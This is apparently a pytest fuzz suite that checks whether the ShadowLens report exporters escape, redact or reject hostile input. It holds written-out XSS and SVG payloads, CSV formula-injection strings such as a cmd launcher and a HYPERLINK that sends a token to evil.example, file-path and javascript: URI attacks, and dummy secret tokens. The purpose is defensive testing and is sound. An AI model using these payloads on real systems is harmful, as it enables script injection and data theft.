"""Wave 20a adversarial fuzz & polish suite for ShadowLens report exporters.

Covers HTML, Slides, Markdown, JSON, CSV, SARIF, IDE (LSP + VS Code matcher),
and standard PDF exporters against XSS/SVG/CSS/URL payloads, secret leakage,
NaN/Infinity/bool/giant-integer inputs, CSV formula injection, URI schemes,
64KB giant findings/evidence chains, offline CSP, and bilingual rendering.
"""

from __future__ import annotations

import csv
import io
import json
import random
import sys
import time
import types
import zipfile
from html.parser import HTMLParser
from typing import Any
from unittest.mock import patch

import pytest

from app.services.deliverable_bundle import (
    _neutralize_csv_cell,
    build_deliverable_zip,
    build_findings_csv,
)
from app.services.executive_slide_generator import generate_executive_slides
from app.services.html_report import dag_charts as hr_dag
from app.services.html_report import proof_cards as hr_proof
from app.services.html_report import proof_extractors as hr_ext
from app.services.html_report_generator import (
    HTML_REPORT_CSP,
    REPORT_JS,
    extract_hotspots_data,
    extract_reachable_sca_summary,
    extract_score_value,
    generate_interactive_html_report,
    highlight_diff_pygments,
    normalize_cwe_id,
    render_horizontal_bars_svg,
    render_score_gauge_svg,
    render_shadowlens_emblem_svg,
    render_side_by_side_diff,
    safe_json_for_script,
)
from app.services.ide_diagnostics_exporter import (
    LSP_SCHEMA,
    VSCODE_MATCHER_SCHEMA,
    _safe_rel_path,
    export_ide_diagnostics,
)
from app.services.pr_audit_renderer import render_pr_markdown
from app.services.report_generator import ReportGenerator
from app.services.report_generator_pkg.issue_processing import process_issues
from app.services.sarif_export import _safe_sarif_rel_path, export_task_sarif
from app.services.task_markdown_report import build_task_markdown_report

SEED = 20270120
EXPECTED_CSP = (
    "default-src 'none'; style-src 'unsafe-inline'; script-src 'unsafe-inline'; "
    "img-src data:; font-src data:;"
)

# Synthetic secret tokens shaped to trigger redaction rules.
TOK_OPENAI = "sk-proj-W20FuzzDummyKey0123456789abcdef"
TOK_GITHUB = "ghp_W20FuzzGitHubTok0123456789abcdef01"
TOK_AWS = "AKIAIOSFODNN7EXAMPLE"
TOK_GOOGLE = "AIzaSyW20DummyKeyForFuzzTest0123456789ab"
TOK_BEARER = "Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJmdXp6In0.W20DummySig"
DB_PASS_PG = "W20PgPass98765"
DB_URL_PG = f"postgresql://fuzzadmin:{DB_PASS_PG}@db.internal.local:5432/prod"
DB_PASS_MONGO = "W20MongoPass54321"
DB_URL_MONGO = f"mongodb+srv://fuzzuser:{DB_PASS_MONGO}@cluster.internal.local/app"
PRIV_KEY_RSA = (
    "-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEAW20DUMMYKEYDATA\n"
    "-----END RSA PRIVATE KEY-----"
)
PRIV_KEY_OPENSSH = (
    "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAW20DUMMY\n"
    "-----END OPENSSH PRIVATE KEY-----"
)
SECRET_NEEDLES: tuple[str, ...] = (
    TOK_OPENAI,
    TOK_GITHUB,
    TOK_AWS,
    TOK_GOOGLE,
    "W20DummySig",
    DB_PASS_PG,
    DB_PASS_MONGO,
    "MIIEowIBAAKCAQEAW20DUMMYKEYDATA",
    "b3BlbnNzaC1rZXktdjEAW20DUMMY",
)

XSS_PAYLOADS: tuple[str, ...] = (
    "<script>alert(1)</script>",
    "</SCRIPT><ScRiPt>alert(2)</ScRiPt>",
    '"><svg/onload=alert(1)>',
    "' onclick=alert(1) x='",
    "url(https://evil.example/paint.svg)",
    "javascript:alert(1)",
    "JaVaScRiPt:alert(1)",
    "data:text/html,<script>alert(1)</script>",
    "data:image/svg+xml,<svg onload=alert(1)>",
    "file:///etc/passwd",
    'x"; } body { background: url(https://evil.example/x); } /*',
    "expression(alert(1))",
    "1234567\\",
    "line1\u2028</script>\u2029",
)

CSV_FORMULA_CASES: tuple[str, ...] = (
    "=CMD|' /C calc'!A0",
    "+1+1",
    "-2+3",
    "@SUM(A1:A2)",
    "\t=1+1",
    "\r=1+1",
    "\n=1+1",
    " =CMD()",
    "   \t+1+1",
    "\u00a0=CMD()",
    "\x00=CMD()",
    "\x0b+1",
    "\x0c-1",
    "\r\n@SUM(1)",
)

URI_ATTACKS: tuple[str, ...] = (
    "javascript:alert(1)",
    "JaVaScRiPt:alert(1)",
    "data:text/html,<script>alert(1)</script>",
    "file:///etc/passwd",
    "http://evil.example/x.py",
    "https://evil.example/x.py",
    "/etc/passwd",
    "../secret.env",
    "C:\\Windows\\System32\\cmd.exe",
)


class _HtmlSecurityAuditor(HTMLParser):
    def __init__(self) -> None:
        super().__init__(convert_charrefs=False)
        self.meta_csp: list[str] = []
        self.scripts: list[str] = []
        self.event_handlers: list[tuple[str, str]] = []
        self.dangerous_uris: list[tuple[str, str, str]] = []
        self.external_urls: list[tuple[str, str, str]] = []
        self._in_script = False
        self._buf: list[str] = []

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        low = tag.lower()
        amap = {k.lower(): (v or "") for k, v in attrs}
        for k, v in attrs:
            lk = k.lower()
            val = v or ""
            if lk.startswith("on"):
                self.event_handlers.append((low, lk))
            if lk in {"src", "href", "action", "formaction", "xlink:href"}:
                stripped = val.strip().lower()
                if stripped.startswith(("javascript:", "vbscript:", "data:text/html", "file:")):
                    self.dangerous_uris.append((low, lk, val))
                if low in {"script", "link", "img", "iframe", "object", "embed"} and stripped:
                    if not stripped.startswith(
                        ("data:image/png;base64,", "data:image/jpeg;base64,")
                    ):
                        self.external_urls.append((low, lk, val))
            if (
                lk in {"fill", "stroke"}
                and "url(" in val.lower()
                and not val.strip().startswith("url(#")
            ):
                self.external_urls.append((low, lk, val))
        if low == "meta" and amap.get("http-equiv", "").lower() == "content-security-policy":
            self.meta_csp.append(amap.get("content", ""))
        if low == "script":
            self._in_script = True
            self._buf = []

    def handle_endtag(self, tag: str) -> None:
        if tag.lower() == "script" and self._in_script:
            self.scripts.append("".join(self._buf))
            self._in_script = False
            self._buf = []

    def handle_data(self, data: str) -> None:
        if self._in_script:
            self._buf.append(data)


def _audit(doc: str) -> _HtmlSecurityAuditor:
    aud = _HtmlSecurityAuditor()
    aud.feed(doc)
    aud.close()
    return aud


def _assert_no_secrets(text: str, ctx: str) -> None:
    lowered = text.lower()
    for needle in SECRET_NEEDLES:
        assert needle.lower() not in lowered, f"Secret leaked in {ctx}: {needle!r}"


def _assert_strict_json(obj: Any) -> str:
    dumped = json.dumps(obj, ensure_ascii=False, allow_nan=False)
    json.loads(
        dumped,
        parse_constant=lambda c: (_ for _ in ()).throw(ValueError(f"Non-finite JSON: {c}")),
    )
    return dumped


def test_nan_inf_and_bool_hardening_across_html_and_slides() -> None:
    assert HTML_REPORT_CSP == EXPECTED_CSP
    # Score extractors reject NaN / Inf / -Inf / bool instead of clamping to 100.0 / 0.0.
    for bad in (float("nan"), float("inf"), float("-inf"), True, False, "99"):
        assert extract_score_value({"security_score": bad}) is None
    assert extract_score_value({"security_score": 82.5}) == 82.5

    # Score gauge renders empty dash rather than 100/100 on non-finite values.
    for bad in (float("nan"), float("inf"), float("-inf"), None):
        svg = render_score_gauge_svg(bad)
        assert "100/100" not in svg
        assert "—" in svg

    # Horizontal bars skip NaN/Inf without ValueError/OverflowError.
    bar_svg = render_horizontal_bars_svg(
        [(f"a-{TOK_OPENAI}", float("nan")), ("b", float("inf")), ("c", 25.0)],
        max_value=float("nan"),
        bar_color="url(https://evil.example/x)",
        aria_label=f"chart-{TOK_GITHUB}",
    )
    assert "nan" not in bar_svg.lower()
    assert "inf" not in bar_svg.lower()
    assert "url(" not in bar_svg.lower()
    _assert_no_secrets(bar_svg, "render_horizontal_bars_svg")

    # Hotspots drop non-finite scores instead of turning NaN into 100.0.
    _, hs_bars, _ = extract_hotspots_data(
        {
            "quality_hotspots": {
                "hotspots": {"nan.py": float("nan"), "inf.py": float("inf"), "ok.py": 42.0},
                "list_unused": None,
            }
        },
        [],
        "quality",
    )
    assert hs_bars == [("ok.py", 42.0)]

    # Reachable SCA summary rejects NaN/Inf/bool/unparseable ints and clamps pct.
    sca = extract_reachable_sca_summary(
        {
            "reachable_sca": {
                "summary": {
                    "reachable_confirmed": float("nan"),
                    "imported_only": float("inf"),
                    "unreachable_dependency": "oops",
                    "total_vulnerabilities": True,
                    "total_dependencies": "9" * 20,
                    "noise_reduction_pct": float("nan"),
                },
                "top_reachable_cves": [
                    {"cve_id": "CVE-2026-1", "reachability": "reachable_confirmed"}
                ],
            }
        }
    )
    assert sca is not None
    assert sca["reachable_confirmed"] == 1
    assert sca["imported_only"] == 0
    assert sca["unreachable_dependency"] == 0
    assert sca["total_dependencies"] == 0
    assert 0.0 <= sca["noise_reduction_pct"] <= 100.0

    # Proof extractors sanitize NaN/Inf elapsed_ms, growth_ratio, timings_ms, and topology evidence JSON.
    native = hr_ext._extract_native_proof(
        {
            "redos_proof": {
                "verified": True,
                "elapsed_ms": float("inf"),
                "timing_curve": {
                    "lengths": [10, 20],
                    "timings_ms": [float("nan"), float("inf")],
                    "growth_ratio": float("nan"),
                    "catastrophic": True,
                },
            }
        },
        "redos_proof",
    )
    assert native["elapsed_ms"] == 0.0
    assert native["timing_curve"]["timings_ms"] == [None, None]
    assert native["timing_curve"]["growth_ratio"] is None

    topo = hr_ext._extract_topology_proof(
        {
            "topology_proof": {
                "verified": True,
                "elapsed_ms": float("nan"),
                "evidence": {
                    "latency": float("nan"),
                    "peak": float("inf"),
                    "headers": [{"name": "X-Api-Key", "Value": TOK_OPENAI}],
                },
            }
        }
    )
    assert topo["elapsed_ms"] == 0.0
    parsed_ev = json.loads(
        topo["evidence"],
        parse_constant=lambda c: (_ for _ in ()).throw(ValueError(f"bad JSON {c}")),
    )
    assert parsed_ev["latency"] is None and parsed_ev["peak"] is None
    _assert_no_secrets(topo["evidence"], "topology_proof evidence")

    # Full HTML report & Slides handle NaN/Inf coverage ledger and hotspot metrics cleanly.
    html_doc = generate_interactive_html_report(
        {"id": "t-nan", "security_score": float("nan"), "analyzed_files": TOK_OPENAI},
        [
            {
                "id": "f1",
                "title": "ReDoS",
                "severity": "high",
                "verification_artifact": {
                    "redos_proof": {
                        "verified": True,
                        "timing_curve": {
                            "lengths": [TOK_GITHUB, 20],
                            "timings_ms": [float("nan"), float("inf")],
                            "growth_ratio": float("inf"),
                            "catastrophic": True,
                        },
                    }
                },
            }
        ],
        repo_stats={
            "coverage_ledger": {
                "total_registered": TOK_AWS,
                "first_party_analyzed": TOK_GOOGLE,
                "skipped_generated": float("nan"),
                "skipped_vendor": float("inf"),
                "skipped_test": "bad",
                "skipped_asset": True,
            },
            "quality_hotspots": {
                "hotspots": {"a.py": float("nan"), "b.py": 55.0},
                "metrics_summary": {"bad": float("nan"), "ok": 3},
            },
        },
        audit_domain="quality",
        locale="en",
    )
    _assert_no_secrets(html_doc, "html_report nan/secret coverage_ledger")
    assert "nanx" not in html_doc.lower()
    assert "infms" not in html_doc.lower()
    assert "bad=nan" not in html_doc.lower()

    slides = generate_executive_slides(
        {"id": "t-s", "security_score": float("inf"), "branch_name": "main"},
        [{"title": "T", "severity": "high", "file_path": "a.py", "line_start": 1}],
        repo_stats={"quality_hotspots": {"hotspots": {"a.py": float("nan")}}},
        audit_domain="quality",
        locale="en",
    )
    assert "100/100" not in slides
    assert _audit(slides).meta_csp == [EXPECTED_CSP]


def test_secret_redaction_svg_hardening_and_prototype_key_safety() -> None:
    # Emblem & SVG color guard blocks external url(...) paint servers.
    emblem = render_shadowlens_emblem_svg(32, color="url(https://evil.example/paint.svg)")
    assert "url(" not in emblem.lower()
    assert _audit(emblem).external_urls == []

    # Attack-path SVG redacts kind/edge_kind/role and sanitizes svg_id.
    dag = hr_dag._render_attack_path_svg(
        [
            {"kind": TOK_OPENAI, "label": DB_URL_PG, "loc": DB_URL_MONGO},
            {"kind": f"sink-{PRIV_KEY_RSA}", "label": TOK_BEARER, "loc": PRIV_KEY_OPENSSH},
        ],
        svg_id='ev0"><script>alert(1)</script>',
        title=f"path {TOK_GITHUB}",
    )
    aud = _audit(dag)
    assert aud.event_handlers == []
    assert aud.external_urls == []
    assert "<script" not in dag.lower()
    assert 'id="arr-' in dag
    _assert_no_secrets(dag, "attack_path_svg")

    # ReDoS sparkline redacts lengths and handles NaN/Inf.
    spark = hr_dag._render_redos_sparkline_svg(
        {"lengths": [TOK_OPENAI, 20], "timings_ms": [float("inf"), 12.5]}
    )
    _assert_no_secrets(spark, "redos_sparkline_svg")
    assert "infms" not in spark.lower()
    assert "nan" not in spark.lower()

    # Finding normalizer redacts line_start / line_end / evidence_chain step & line_start / hop_count.
    norm = hr_proof._normalize_finding_record(
        {
            "id": "f-sec",
            "title": "Leak test",
            "severity": "critical",
            "file_path": f"app/{DB_URL_PG}.py",
            "line_start": TOK_OPENAI,
            "line_end": TOK_GITHUB,
            "description": f"{PRIV_KEY_RSA}\n{PRIV_KEY_OPENSSH}\n{DB_URL_MONGO}",
            "evidence_chain": [
                {
                    "step": TOK_AWS,
                    "role": f"src-{TOK_GOOGLE}",
                    "file_path": "a.py",
                    "line_start": TOK_OPENAI,
                }
            ],
        },
        0,
        {},
    )
    _assert_no_secrets(json.dumps(norm), "normalized finding record")

    doc = generate_interactive_html_report(
        {"id": "t-cc"},
        [
            {
                "id": "f-proto",
                "title": "Prototype tier",
                "severity": "high",
                "verification_tier": "constructor",
            }
        ],
        repo_stats={
            "call_chains": [
                {
                    "entrypoint_label": "entry",
                    "sink_label": "sink",
                    "hop_count": TOK_OPENAI,
                    "hops": "x" * 1024,
                    "dispatch_hops": "y" * 1024,
                }
            ]
        },
        locale="en",
    )
    _assert_no_secrets(doc, "call_chain hop_count")
    assert "Object.create(null)" in REPORT_JS
    assert _audit(doc).meta_csp == [EXPECTED_CSP]


def test_bilingual_html_report_labels_and_64kb_adversarial_perf() -> None:
    findings = [
        {"id": f"f-{i}", "title": f"Finding {i}", "severity": "critical", "file_path": f"a{i}.py"}
        for i in range(14)
    ]
    sca_stats = {
        "reachable_sca": {
            "summary": {
                "total_dependencies": 5,
                "total_vulnerabilities": 2,
                "reachable_confirmed": 1,
                "imported_only": 1,
                "unreachable_dependency": 0,
            },
            "top_reachable_cves": [
                {
                    "cve_id": "CVE-2026-9999",
                    "package": "demo",
                    "installed_version": "1.0.0",
                    "severity": "high",
                    "reachability": "reachable_confirmed",
                    "fixed_version": "1.1.0",
                }
            ],
        }
    }
    zh_doc = generate_interactive_html_report(
        {"id": "t-zh"}, findings, repo_stats=sca_stats, locale="zh-CN"
    )
    en_doc = generate_interactive_html_report(
        {"id": "t-en"}, findings, repo_stats=sca_stats, locale="en-US"
    )
    assert 'lang="zh-CN"' in zh_doc
    assert "依赖包" in zh_doc and "另外 2 项" in zh_doc
    assert 'lang="en"' in en_doc
    assert "<th>Package</th>" in en_doc and "+2 more" in en_doc

    # 64KB giant integer CWE & zero-flood CWE must not raise ValueError or stall.
    t0 = time.perf_counter()
    assert normalize_cwe_id("9" * 64000) is None
    assert normalize_cwe_id("0" * 40000 + "a") is None
    assert normalize_cwe_id("cwe-00089") == "CWE-89"
    assert (time.perf_counter() - t0) < 0.2

    # 64KB hunk digits, CRLF/CR diffs, and 64KB single-line diff.
    giant_hunk = f"--- a/x\n+++ b/x\n@@ -{'9' * 64000} +1 @@\n-old\r\n+new\r+next"
    t0 = time.perf_counter()
    sbs = render_side_by_side_diff(giant_hunk)
    hl = highlight_diff_pygments(f"--- a/x\r\n+++ b/x\r\n@@ -1 +1 @@\r\n+{'a' * 64000}\r")
    assert (time.perf_counter() - t0) < 0.5
    assert "\r" not in hl
    assert "diff-sbs-table" in sbs

    # 64KB giant finding & evidence chain completes quickly with strict CSP and escaped JSON.
    giant_finding = {
        "id": "f-64k",
        "title": "T" * 64000,
        "description": ("D" * 63900) + " " + TOK_OPENAI + " " + XSS_PAYLOADS[0],
        "code_snippet": ("C" * 63900) + "\n" + PRIV_KEY_RSA,
        "fix_diff": "--- a/x.py\n+++ b/x.py\n@@ -1 +1 @@\n-" + "a" * 32000 + "\n+" + "b" * 32000,
        "severity": "critical",
        "file_path": "src/giant.py",
        "evidence_chain": [
            {
                "step": i,
                "role": "propagator",
                "file_path": f"src/s{i}.py",
                "line_start": i + 1,
                "explanation": "E" * 1024,
            }
            for i in range(64)
        ],
    }
    t0 = time.perf_counter()
    giant_doc = generate_interactive_html_report({"id": "t-64k"}, [giant_finding], locale="en-US")
    elapsed_ms = (time.perf_counter() - t0) * 1000
    assert elapsed_ms < 2000, f"64KB HTML report took {elapsed_ms:.1f}ms"
    aud = _audit(giant_doc)
    assert aud.meta_csp == [EXPECTED_CSP]
    assert aud.event_handlers == []
    assert aud.dangerous_uris == []
    _assert_no_secrets(giant_doc, "64KB giant HTML report")

    # Strict JSON script payload safety.
    encoded = safe_json_for_script(
        {"x": XSS_PAYLOADS[13], "nan": float("nan"), "inf": float("inf")}
    )
    assert "<" not in encoded and ">" not in encoded and "\u2028" not in encoded
    assert json.loads(encoded) == {"x": XSS_PAYLOADS[13], "nan": None, "inf": None}


def test_standard_pdf_issue_processing_and_non_finite_score() -> None:
    # Uppercase severity sorts properly; unknown stays UNKNOWN; line_range redacted; mixed code list safe.
    processed = process_issues(
        [
            {"title": "low", "severity": "low"},
            {
                "title": f"crit {XSS_PAYLOADS[0]} {TOK_OPENAI}",
                "severity": "CRITICAL",
                "line_start": TOK_GITHUB,
                "line_end": TOK_AWS,
                "code_snippet": ["line1", 123, None, TOK_GOOGLE],
            },
            {"title": "weird", "severity": f'extreme" onclick="alert(1) {TOK_OPENAI}'},
        ]
    )
    assert processed[0]["severity"] == "critical"
    assert processed[0]["severity_label"] == "CRITICAL"
    assert processed[2]["severity"] == "info"
    assert processed[2]["severity_label"] == "UNKNOWN"
    for item in processed:
        for field in ("title", "description", "code_snippet", "line_range", "severity_label"):
            val = item.get(field)
            if val is not None:
                _assert_no_secrets(str(val), f"process_issues.{field}")

    captured: list[dict[str, Any]] = []

    class _FakeHtml:
        def __init__(self, *, string: str, url_fetcher: Any) -> None:
            captured.append({"string": string, "url_fetcher": url_fetcher})

        def write_pdf(self, buf: io.BytesIO, **_kwargs: Any) -> None:
            buf.write(b"%PDF-1.4\n%w20\n")

    class _FakeFonts:
        pass

    class _FakeResp:
        def __init__(self, url: str, body: bytes, headers: dict[str, str]) -> None:
            self.url, self.body, self.headers = url, body, headers

    fake_weasy = types.ModuleType("weasyprint")
    fake_weasy.HTML = _FakeHtml  # type: ignore[attr-defined]
    fake_text = types.ModuleType("weasyprint.text")
    fake_fonts = types.ModuleType("weasyprint.text.fonts")
    fake_fonts.FontConfiguration = _FakeFonts  # type: ignore[attr-defined]
    fake_urls = types.ModuleType("weasyprint.urls")
    fake_urls.URLFetcherResponse = _FakeResp  # type: ignore[attr-defined]

    with patch.dict(
        sys.modules,
        {
            "weasyprint": fake_weasy,
            "weasyprint.text": fake_text,
            "weasyprint.text.fonts": fake_fonts,
            "weasyprint.urls": fake_urls,
        },
    ):
        for bad_score in (float("nan"), float("inf"), float("-inf"), True, None, "bad"):
            pdf_bytes = ReportGenerator.generate_task_report(
                {"id": f"t-{TOK_OPENAI}", "quality_score": bad_score, "branch_name": "main"},
                processed,
                project=f"P {XSS_PAYLOADS[2]} {DB_URL_PG}",
                locale="en",
            )
            assert pdf_bytes.startswith(b"%PDF-")

    assert len(captured) == 6
    for idx, cap in enumerate(captured):
        aud = _audit(cap["string"])
        assert aud.scripts == []
        assert aud.event_handlers == []
        assert aud.dangerous_uris == []
        _assert_no_secrets(cap["string"], f"standard PDF #{idx}")
        for uri in URI_ATTACKS:
            with pytest.raises(ValueError):
                cap["url_fetcher"](uri)


def test_cross_exporter_csv_sarif_ide_markdown_and_zip_fuzz() -> None:
    rng = random.Random(SEED)

    # CSV formula injection neutralization.
    for payload in CSV_FORMULA_CASES:
        assert _neutralize_csv_cell(payload) == f"'{payload}"
    csv_bytes = build_findings_csv(
        [
            {
                "id": "c1",
                "title": f"=HYPERLINK('http://evil.example?{TOK_OPENAI}')",
                "severity": "high",
                "file_path": "\n+CMD()",
                "description": f"\u00a0@SUM(1) {DB_URL_PG}",
            }
        ],
        locale="en",
    )
    assert csv_bytes.startswith(b"\xef\xbb\xbf")
    csv_text = csv_bytes[3:].decode("utf-8")
    _assert_no_secrets(csv_text, "csv export")
    rows = list(csv.reader(io.StringIO(csv_text, newline="")))
    assert len(rows) == 2
    assert rows[1][4].startswith("'") and rows[1][5].startswith("'") and rows[1][13].startswith("'")

    # URI schemes rejected by SARIF and IDE exporters.
    for bad_uri in URI_ATTACKS:
        assert _safe_sarif_rel_path(bad_uri) == ""
        assert _safe_rel_path(bad_uri) == ""

    findings = [
        {
            "id": f"f-{i}",
            "title": f"{rng.choice(XSS_PAYLOADS)} {TOK_OPENAI}",
            "severity": rng.choice(("critical", "high", "medium", "low")),
            "file_path": "src/app.py" if i % 2 == 0 else rng.choice(URI_ATTACKS),
            "line_start": i + 1,
            "description": f"{DB_URL_PG} {PRIV_KEY_RSA}",
            "verification_artifact": {
                "redos_proof": {
                    "verified": True,
                    "timing_curve": {
                        "lengths": [10, 20],
                        "timings_ms": [float("nan"), float("inf")],
                        "growth_ratio": float("nan"),
                    },
                }
            },
        }
        for i in range(10)
    ]

    sarif = export_task_sarif({"id": f"t-{TOK_GITHUB}"}, findings, kind="agent")
    _assert_no_secrets(_assert_strict_json(sarif), "sarif export")

    lsp = export_ide_diagnostics(findings, format="lsp", task_id=f"t-{TOK_AWS}")
    assert lsp["schema"] == LSP_SCHEMA
    _assert_no_secrets(_assert_strict_json(lsp), "ide lsp export")

    vscode = export_ide_diagnostics(findings, format="vscode_matcher", task_id=f"t-{TOK_GOOGLE}")
    assert vscode["schema"] == VSCODE_MATCHER_SCHEMA
    _assert_no_secrets(_assert_strict_json(vscode), "ide vscode export")

    task_md = build_task_markdown_report(
        {"id": f"t-{TOK_OPENAI}", "quality_score": 77.5, "branch_name": "main"},
        findings,
        project=f"Proj {XSS_PAYLOADS[0]}",
        locale="en",
    )
    _assert_no_secrets(task_md, "task_markdown_report")
    # Inline code spans and fenced code blocks render literally in GFM.
    md_outside_code = "\n".join(
        line for line in task_md.splitlines() if not line.startswith("- **Location**:")
    )
    assert "<script>" not in md_outside_code

    pr_md = render_pr_markdown(
        findings,
        base_ref=f"main`{XSS_PAYLOADS[0]}",
        head_ref=f"feat`{TOK_GITHUB}",
    )
    _assert_no_secrets(pr_md, "pr_audit_renderer")
    assert "<script>" not in pr_md

    z = build_deliverable_zip(
        task={"id": f"zip-{TOK_OPENAI}", "generated_at": "2027-01-02T00:00:00+00:00"},
        project_name=f"ZipProj {XSS_PAYLOADS[0]} {TOK_GITHUB}",
        active_findings=findings,
        locale="en",
    )
    with zipfile.ZipFile(io.BytesIO(z), "r") as zf:
        assert zf.testzip() is None
        for name in zf.namelist():
            data = zf.read(name).decode("utf-8")
            _assert_no_secrets(data, f"zip:{name}")
            if name.endswith(".html"):
                aud = _audit(data)
                assert aud.meta_csp == [EXPECTED_CSP]
                assert aud.event_handlers == []
                assert aud.dangerous_uris == []
